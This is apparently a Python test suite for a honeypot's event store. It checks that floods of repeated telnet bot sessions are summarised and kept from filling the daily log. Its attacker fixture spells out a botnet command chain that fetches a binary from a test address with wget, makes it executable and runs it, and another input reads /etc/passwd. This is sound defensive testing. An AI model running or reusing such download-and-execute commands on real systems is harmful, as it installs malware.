"""One loud attacker must not fill the log of the day."""
import io
import json
import os
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout

import helper  # noqa: F401  (finds room22)
from room22 import story
from room22.vault import Vault

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
WAVE = ['start', 'enable', 'config terminal', 'system', 'linuxshell', 'su', 'sh', 'cd /tmp; rm -rf i; wget http://198.18.0.9:49761/i; chmod 777 i; ./i']


class Crowd(unittest.TestCase):
    ROOM = 200_000                                          # 10 kB for one network

    def setUp(self):
        d = tempfile.TemporaryDirectory()
        self.addCleanup(d.cleanup)
        self.d, self.n = d.name, 0
        self.v = Vault(self.d, {'events_per_day': self.ROOM})

    def visit(self, ip, commands=(), person=None, close=True):
        self.n += 1
        id_ = '%010x' % self.n
        say = lambda ev, **k: self.assertTrue(self.v.take(json.dumps({'k': 'event', 't': time.time(), 'ev': ev, 'id': id_, 'ip': ip, **k})))
        say('knock', client='telnet', hassh=None)
        say('login', user='root', password='x', ok=bool(commands))
        for c in commands:
            say('command', text=c, n=1)
        if person is not None:
            say('person', yes=person, why='typed')
        if commands:
            self.v.take(json.dumps({'k': 'cast', 'id': id_, 'head': {'version': 2, 'room22': {'ip': ip, 'person': person}}, 'frames': [[1, 'm', c] for c in commands] + [[2, 'o', 'x']]}))
        if close:
            say('close', seconds=1, commands=len(commands), tries=1, why='left')
        return id_

    def log(self, end=True):
        if end:
            self.v.close()
        with open([e.path for e in os.scandir(self.d) if e.name.startswith('events-')][0], encoding='utf-8') as f:
            return [json.loads(x) for x in f]

    def casts(self):
        return {f[:10] for _, _, fs in os.walk(self.d + '/casts') for f in fs}

    def test_a_wave(self):
        many = [self.visit('198.51.100.%d' % (i % 3), WAVE) for i in range(150)]
        quiet = self.visit('203.0.113.9', ['uname -a'])
        new = self.visit('198.51.100.1', [*WAVE, 'cat /etc/passwd'])
        person = self.visit('198.51.100.2', WAVE, person=True)
        silent = self.visit('198.51.100.2')
        log = self.log()
        written = {i: [e['ev'] for e in log if e.get('id') == i] for i in (many[0], many[-1], quiet, new, person, silent)}
        whole = ['knock', 'login', *['command'] * len(WAVE), 'close']
        self.assertEqual(written[many[0]], whole)
        self.assertEqual(written[many[-1]], [])
        self.assertEqual(written[quiet], ['knock', 'login', 'command', 'close'])
        self.assertEqual(written[new], [*whole[:-1], 'command', 'close'])               # all of it, also what came before the new thing
        self.assertEqual(written[person], [*whole[:-1], 'person', 'close'])
        self.assertEqual(written[silent], [])
        more = [e for e in log if e['ev'] == 'repeat']
        full = len({e['id'] for e in log if 'id' in e})
        self.assertEqual(sum(e['visits'] for e in more) + full, 154)                    # nobody is forgotten
        self.assertEqual(sum(e['commands'] for e in more), (sum(e['visits'] for e in more) - 1) * len(WAVE))
        self.assertEqual({e['ip'] for e in more}, {'198.51.100.%d' % i for i in range(3)})
        self.assertLess(self.v.used, self.ROOM / 6)
        self.assertLess(len(self.casts() & set(many)), 20)
        self.assertLessEqual({quiet, new, person}, self.casts())

    def test_nothing_changes_on_a_normal_day(self):
        self.v = Vault(self.d)
        ids = [self.visit('198.51.100.%d' % (i % 3), WAVE[:3]) for i in range(20)] + [self.visit('203.0.113.7', close=False)]
        log = self.log()
        self.assertEqual([sum(e.get('id') == i for e in log) for i in ids], [6] * 20 + [2])
        self.assertNotIn('repeat', {e['ev'] for e in log})

    def test_twenty_recordings_of_a_script(self):
        self.v = Vault(self.d)
        same = [self.visit('198.51.100.%d' % i, WAVE) for i in range(25)]
        person = self.visit('198.51.100.7', WAVE, person=True)
        self.assertEqual(self.casts(), {*same[:20], person})
        self.assertEqual(sum(e['ev'] == 'close' for e in self.log()), 26)               # the list of commands is there for all

    def test_new_things_have_an_end_too(self):
        """Somebody who types something else each time gets twice the room, not more."""
        for i in range(200):
            self.visit('198.51.100.7', ['echo ' + ''.join(chr(97 + i // 26 ** k % 26) for k in range(3)) + ' x' * 40])
        self.log()
        self.assertLess(self.v.used, 2.4 * self.ROOM / 20)

    def test_the_last_quarter_is_for_others(self):
        for i in range(400):
            self.visit('198.18.%d.9' % (i % 40), WAVE)
        before = self.v.used
        late = self.visit('203.0.113.9', ['id', 'w'])
        log = self.log()
        self.assertLess(before, self.ROOM * .8)
        self.assertEqual([e['ev'] for e in log if e.get('id') == late], ['knock', 'login', 'command', 'command', 'close'])
        self.assertNotIn('log-full', {e['ev'] for e in log})

    def test_a_restart_remembers(self):
        for i in range(40):
            self.visit('198.51.100.7', WAVE)
        self.v.close()
        spent, used, casts = dict(self.v.crowd.spent), self.v.used, self.v.cast_used
        self.v = Vault(self.d, {'events_per_day': self.ROOM})
        self.v.today()
        self.assertEqual((self.v.used, self.v.cast_used), (used, casts))
        self.assertAlmostEqual(self.v.crowd.spent['198.51.100'], spent['198.51.100'], delta=300)
        again = [self.visit('198.51.100.7', WAVE) for _ in range(3)]
        self.assertFalse({e.get('id') for e in self.log()} & set(again[1:]))

    def test_the_program_says_goodbye(self):
        """systemd stops the storage program. The counts still go on the disk."""
        r, w = os.pipe()
        code = 'import sys; sys.path.insert(0, %r); from room22 import lock, vault; lock.lock = lambda *_: None; vault.run(%r, {"events_per_day": %d}, %d)' % (ROOT, self.d, self.ROOM, r)
        p = subprocess.Popen([sys.executable, '-W', 'ignore', '-c', code], pass_fds=[r])
        os.close(r)
        sent, self.v.take = [], lambda line: sent.append(line) or True
        for i in range(60):
            self.visit('198.51.100.7', WAVE)
        for x in sent:
            os.write(w, x.encode() + b'\n')
        for _ in range(100):
            time.sleep(.1)
            if len(self.casts()) >= 6:
                break
        time.sleep(1)
        p.terminate()
        self.assertEqual(p.wait(10), 0)
        os.close(w)
        self.assertGreater(sum(e['visits'] for e in self.log(False) if e['ev'] == 'repeat'), 40)

    def log_lines(self, what):
        out = io.StringIO()
        with redirect_stdout(out):
            what(self.d)
        return out.getvalue()

    def test_you_see_it(self):
        for i in range(60):
            self.visit('198.51.100.7', WAVE)
        self.v.close()
        self.assertRegex(self.log_lines(story.visits), r'198\.51\.100\.7 came \d\d times more and did nothing new \(\d\d times inside\)')
        self.assertRegex(self.log_lines(story.report), r'Repeats, only counted +\d\d\n')
        self.assertIn('FULL', story.told({'ev': 'log-full'}))


if __name__ == '__main__':
    unittest.main()
